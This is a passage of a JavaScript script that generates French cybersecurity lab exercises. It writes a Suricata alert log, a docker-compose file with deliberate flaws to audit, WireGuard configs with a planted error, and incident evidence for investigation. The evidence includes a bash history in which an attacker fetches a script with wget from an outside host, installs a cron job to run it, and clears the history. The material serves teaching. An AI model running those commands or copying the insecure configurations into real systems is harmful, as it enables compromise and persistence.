  for (let i = 0; i < 4; i++) add(30 + i * 6, '203.0.113.50', [22, 80, 443, 3306][i], 1000001, 'CYBERSAFE Scan de ports SYN', 3);
  for (let i = 0; i < 9; i++) add(600 + i * 7, '203.0.113.42', 80, 1000002, 'CYBERSAFE Tentatives multiples sur /login.php', 1);
  for (let i = 0; i < 3; i++) add(1200 + i * 2, '203.0.113.77', 80, 1000003, "CYBERSAFE User-Agent d'outil de scan (Nikto)", 2);
  W('tp-suricata-eve.json', ev.sort((a, b) => a.sec - b.sec).map(e => JSON.stringify(e.o)).join('\n'));
})();

// Supérieur · Docker : composition à auditer + résumé Trivy.
W('tp-docker-compose.yml', `# docker-compose.yml — application de l'intranet (à auditer)
services:
  app:
    image: cybersafe/intranet:latest
    build: .
    privileged: true
    ports:
      - "3000:3000"
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    environment:
      - NODE_ENV=production
      - DB_URL=postgres://intranet:motdepasse123@db:5432/intranet
  db:
    image: postgres:latest
    ports:
      - "5432:5432"
    environment:
      - POSTGRES_USER=intranet
      - POSTGRES_PASSWORD=motdepasse123
`);
W('tp-Dockerfile', `# Dockerfile de l'application
FROM node:16
WORKDIR /app
COPY . .
RUN npm install
EXPOSE 3000
CMD ["node", "server.js"]
`);
W('tp-trivy-resume.txt', `$ trivy image cybersafe/intranet:latest
cybersafe/intranet:latest (debian 11.6)
=======================================
Total: 214 (UNKNOWN: 2, LOW: 98, MEDIUM: 55, HIGH: 47, CRITICAL: 12)

Node.js (node-pkg)
==================
Total: 9 (UNKNOWN: 0, LOW: 1, MEDIUM: 4, HIGH: 3, CRITICAL: 1)

Remarque : l'image de base node:16 n'est plus maintenue (fin de vie : septembre 2023).
`);

// Supérieur · WireGuard : relier deux sites (une erreur à trouver).
W('tp-wg-siteA.conf', `# /etc/wireguard/wg0.conf — SITE A (siège, réseau local 10.10.0.0/24)
[Interface]
Address = 10.99.0.1/24
ListenPort = 51820
PrivateKey = <clé privée du site A>

[Peer]
# Site B (annexe, réseau local 10.20.0.0/24)
PublicKey = <clé publique du site B>
AllowedIPs = 10.99.0.2/32, 10.20.0.0/24
`);
W('tp-wg-siteB.conf', `# /etc/wireguard/wg0.conf — SITE B (annexe, réseau local 10.20.0.0/24)
[Interface]
Address = 10.99.0.2/24
PrivateKey = <clé privée du site B>

[Peer]
# Site A (siège)
PublicKey = <clé publique du site A>
Endpoint = 203.0.113.10:51820
AllowedIPs = 10.99.0.1/32, 10.11.0.0/24
PersistentKeepalive = 25
`);

// Supérieur · investigation : chronologie d'un incident sur un serveur Debian.
(() => {
  const A = [], pid = () => 3000 + (rand() * 5000 | 0);
  A.push('Oct 23 01:58:12 debian-web sshd[' + pid() + ']: Accepted publickey for mlefort from 192.0.2.50 port 50122 ssh2');
  const t0 = 2 * 3600 + 10 * 60;
  for (let i = 0; i < 25; i++) { const s = t0 + i * 17; const h = String(Math.floor(s / 3600)).padStart(2, '0'), m = String(Math.floor(s % 3600 / 60)).padStart(2, '0'), sec = String(s % 60).padStart(2, '0');
    A.push(`Oct 23 ${h}:${m}:${sec} debian-web sshd[${pid()}]: Failed password for deploy from 198.51.100.66 port ${41000 + i} ssh2`); }
  A.push('Oct 23 02:17:42 debian-web sshd[' + pid() + ']: Accepted password for deploy from 198.51.100.66 port 41025 ssh2');
  A.push('Oct 23 02:17:42 debian-web sshd[' + pid() + ']: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)');
  A.push('Oct 23 02:31:05 debian-web sshd[' + pid() + ']: Disconnected from user deploy 198.51.100.66 port 41025');
  W('tp-incident-auth.log', A.join('\n'));
  W('tp-incident-bash_history.txt', `# /home/deploy/.bash_history (récupéré sur l'image disque du serveur)
id
uname -a
cat /etc/passwd
ls -la /var/www/intranet
wget http://198.51.100.66/maj.sh -O /tmp/.maj.sh
chmod +x /tmp/.maj.sh
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.maj.sh") | crontab -
crontab -l
history -c
`);
  W('tp-incident-crontab.txt', `$ sudo crontab -u deploy -l
# m h  dom mon dow   command
*/5 * * * * /tmp/.maj.sh
`);
  W('tp-incident-access.log', `192.0.2.31 - - [23/Oct/2026:01:40:12 +0000] "GET /cours HTTP/1.1" 200 5120 "-" "Mozilla/5.0 Firefox/131.0"
198.51.100.66 - - [23/Oct/2026:02:05:33 +0000] "GET /.env HTTP/1.1" 404 153 "-" "curl/8.5.0"
198.51.100.66 - - [23/Oct/2026:02:05:41 +0000] "GET /deploy.txt HTTP/1.1" 200 98 "-" "curl/8.5.0"
192.0.2.45 - - [23/Oct/2026:02:44:09 +0000] "GET / HTTP/1.1" 200 4120 "-" "Mozilla/5.0 Safari/605.1.15"
`);
  W('tp-incident-deploy.txt', `# Fichier /var/www/intranet/public/deploy.txt (publié par erreur, accessible depuis Internet)
Compte de déploiement : deploy
Serveur : debian-web
Ne pas oublier de changer le mot de passe par défaut !
`);
})();

console.log('Fichiers de TP écrits dans public/labs/ :', fs.readdirSync(OUT).join(', '));
